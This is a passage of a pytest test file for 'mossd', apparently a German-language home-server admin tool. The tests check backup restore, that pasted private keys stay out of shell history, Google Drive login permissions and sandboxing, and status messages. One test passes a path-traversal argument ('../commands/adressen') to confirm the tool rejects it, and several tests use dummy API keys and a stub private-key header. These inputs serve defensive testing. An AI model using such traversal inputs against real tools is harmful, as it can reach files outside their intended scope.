    assert str(left) in done.stderr  # before the key is asked for
    assert not pi.calls("systemd-run")


def test_a_part_of_a_lost_database_is_no_new_device(pi):
    """A new database beside the `-wal` of the old one breaks both. A swap that was cut off: test_pi_update.py."""
    folder = pi.data / "daten"
    (folder / "zurueckgeholt.db").write_text("new")
    (folder / "moss.db-wal").write_text("old")
    done = pi.run("swap", typed="ja\n")
    assert done.returncode == 1
    assert "Nichts starten, nichts löschen" in done.stderr
    assert not (folder / "moss.db").exists()
    assert (folder / "zurueckgeholt.db").read_text() == "new"


def test_a_note_that_is_no_key_brings_nothing_back(pi):
    (pi.outbox / "moss-20261224T023000Z.db.gpg").write_text("x")
    done = pi.run("restore", typed="irgendwas\n")
    assert done.returncode == 1
    assert "Das war nicht der private Schlüssel." in done.stderr
    assert "Kopiere ihn erst, wenn moss danach gefragt hat" in done.stderr
    assert not (pi.data / "daten/zurueckgeholt.db").exists()


# The other pastes, and the null control, are in the job `pi`, through the real `sudo`.
@pytest.mark.parametrize("how", ["Ctrl-C twice", "Ctrl-Z", "the end of the time"])
def test_nothing_of_a_pasted_key_reaches_the_shell(pi, how):
    before, pieces = PASTES[how]
    screen, history = pasted(pi, before, pieces)
    assert "restore" in history  # the shell does write one
    assert "kunstwort" not in screen + history
    assert not [path for path in pi.folder.rglob("*") if path.is_file() and b"kunstwort" in path.read_bytes()]


@pytest.mark.parametrize("command", ["restore", "add parent", "move parent 1"])
def test_a_key_pasted_at_once_into_a_command_that_stops_early(pi, command):
    (pi.folder / "mounted").rename(pi.folder / "was-mounted")
    home = pi.folder / "home"
    home.mkdir()
    # What comes before the command has begun can still be seen on the screen. It must not become a command.
    screen, history = paste(home, f"{pi.deploy}/mossd {command}", [KEY], asks="")
    assert "Zuerst: sudo mossd unlock" in screen
    assert command in history
    assert "kunstwort" not in history


def test_a_note_with_a_heading_above_the_secret_stays_out_of_the_shell(pi):
    home = pi.folder / "home"
    home.mkdir()
    note = "Aus dem Passwortmanager\n\nsk-ant-kunstwort-0123456789\nsk-ant-kunstwort-9876543210\n"
    screen, history = paste(home, f"{pi.deploy}/mossd set claude-key", [note], "Schlüssel für Claude:")
    assert "claude-key" in history
    assert "kunstwort" not in screen + history


@pytest.mark.parametrize("note", [str, lambda key: in_one_line(key) + "\n"], ids=["lines", "one line"])
def test_a_real_key_pasted_at_a_terminal_brings_the_backup_back(pi, key, note):
    public, private = key
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    good(pi.run("set", "backup-key", str(public)))
    good(pi.run("backup"))
    home = pi.folder / "home"
    home.mkdir()
    screen, history = paste(home, f"{pi.deploy}/mossd restore", [note(private)])
    assert "1 Mitglieder" in screen
    assert private.splitlines()[5] not in screen + history


def test_without_the_key_in_the_clipboard_ctrl_d_ends_it_with_the_reason(pi):
    """Whoever copied the command after the key pastes the command."""
    screen, _ = pasted(pi, "", ["sudo mossd restore\n", 0.5, "\x04"])
    assert "Strg-D" in screen.partition("Das war nicht der private Schlüssel.")[0]
    assert "nicht mehr in der" in screen and "Nichts zurückgeholt." in screen


def pasted(pi, before, pieces):
    (pi.outbox / "moss-20261224T023000Z.db.gpg").write_text("x")
    home = pi.folder / "home"
    home.mkdir()
    return paste(home, f"{before}{pi.deploy}/mossd restore", pieces)


def test_the_private_key_is_refused_as_the_public_one(pi):
    wrong = pi.folder / "wrong.asc"
    wrong.write_text("-----BEGIN PGP PRIVATE KEY BLOCK-----\n")
    assert "Das ist der PRIVATE Schlüssel" in pi.run("set", "backup-key", str(wrong)).stderr
    assert not (pi.folder / "etc/moss/sicherung.asc").exists()


# ---- the backups in the Google Drive


def test_the_login_for_the_drive_lies_apart_from_the_calendar(pi):
    assert "Zuerst die Datei von Google" in pi.run("drive", "login").stderr
    assert not pi.calls("systemd-run")
    assert "nicht eingerichtet" in line_of(pi, "in Google Drive:")
    client = pi.data / "kalender/.config/moss/google-client.json"
    client.write_text('{"installed": {"client_secret": "kunstwort"}}')
    done = pi.run("drive", "login")  # moss itself refuses this file, before any network
    assert "google-client.json ist nicht die Datei für eine Desktop-App" in done.stderr
    assert "kunstwort" not in done.stdout + done.stderr + (pi.folder / "calls.jsonl").read_text()
    own = pi.data / "drive/.config/moss"
    assert [(one.name, one.read_text(), one.stat().st_mode & 0o777) for one in own.iterdir()] == [
        ("google-client.json", client.read_text(), 0o600)
    ]
    assert [one.stat().st_mode & 0o777 for one in (own, own.parent, own.parent.parent)] == [0o700] * 3
    step = pi.calls("systemd-run")[-1]
    assert step[-4:] == ["moss.drive", "--login", "--port", "8765"]
    folders = [one for one in step if one.startswith("BindPaths")]
    assert folders == [f"BindPaths=-{pi.data}/drive"]
    assert not [call for call in pi.calls("systemctl") if "moss-upload.service" in call and call[0] == "start"]


def test_the_overview_says_when_the_last_upload_was(pi):
    own, stand = pi.data / "drive/.config/moss", pi.folder / "var/lib/moss-stand/upload"
    own.mkdir(parents=True)
    stand.mkdir(parents=True)
    (own / "google-drive-token.json").touch()
    assert line_of(pi, "in Google Drive:").endswith("  noch nie. Noch einmal: sudo systemctl start moss-upload")
    (stand / "gut").touch()
    assert line_of(pi, "in Google Drive:").endswith("  vor 0 Minuten")
    (stand / "anmelden").touch()
    assert line_of(pi, "in Google Drive:").endswith("eine neue Anmeldung: sudo mossd drive login")


def test_every_bad_line_of_the_overview_names_the_command_that_repairs_it(pi):
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    google = pi.data / "kalender/.config/moss"
    google.mkdir(parents=True, exist_ok=True)
    old = pi.outbox / "moss-20261201T023000Z.db.gpg"
    old.touch()
    os.utime(old, (1796000000, 1796000000))
    (pi.data / "leben/moss").write_text("1796000000\n")
    bad = {"Result": "timeout", "InactiveExitTimestamp": "Thu"}
    told = {f"moss-{name}.service": bad for name in ("calendar", "backup", "upload", "watch")}
    told |= {"moss-bridge.service": {"ActiveState": "failed"}, "moss-chat.service": {"ActiveState": "inactive"}}
    (pi.folder / "units.json").write_text(json.dumps(told))
    said = good(pi.run("status"))
    for label, command in {
        "bridge:": "sudo mossd start",
        "chat:": "sudo mossd start",
        "calendar:": "sudo systemctl start moss-calendar",
        "backup:": "sudo systemctl start moss-backup",
        "letztes Zeichen:": "sudo mossd setup",
        "letzte Sicherung:": "sudo mossd backup",
        "Monatslauf:": "sudo mossd monthly",
        "Claude-Freigabe:": "sudo mossd set claude-release",
    }.items():
        assert command in line_of(pi, label, said), label
    (pi.folder / "mounted").rename(pi.folder / "was-mounted")
    pi.image.touch()
    said = good(pi.run("status"))
    assert "sudo mossd unlock" in line_of(pi, "Datenbereich:", said)
    assert line_of(pi, "letztes Zeichen:", said).endswith("der Datenbereich ist zu")  # not `noch keins`


# ---- for the parts that come later


def test_a_later_part_adds_a_command_and_a_line_of_the_overview(pi):
    folder = pi.deploy / "commands"
    folder.mkdir(exist_ok=True)
    (folder / "adressen.sh").write_text('sag "drei Adressen"\n')
    (folder / "status-zeichen.sh").write_text('sag "Zeichen: gut"\n')
    assert good(pi.run("adressen")) == "drei Adressen\n"
    assert "Zeichen: gut" in good(pi.run("status"))
    assert pi.run("../commands/adressen").returncode == 1
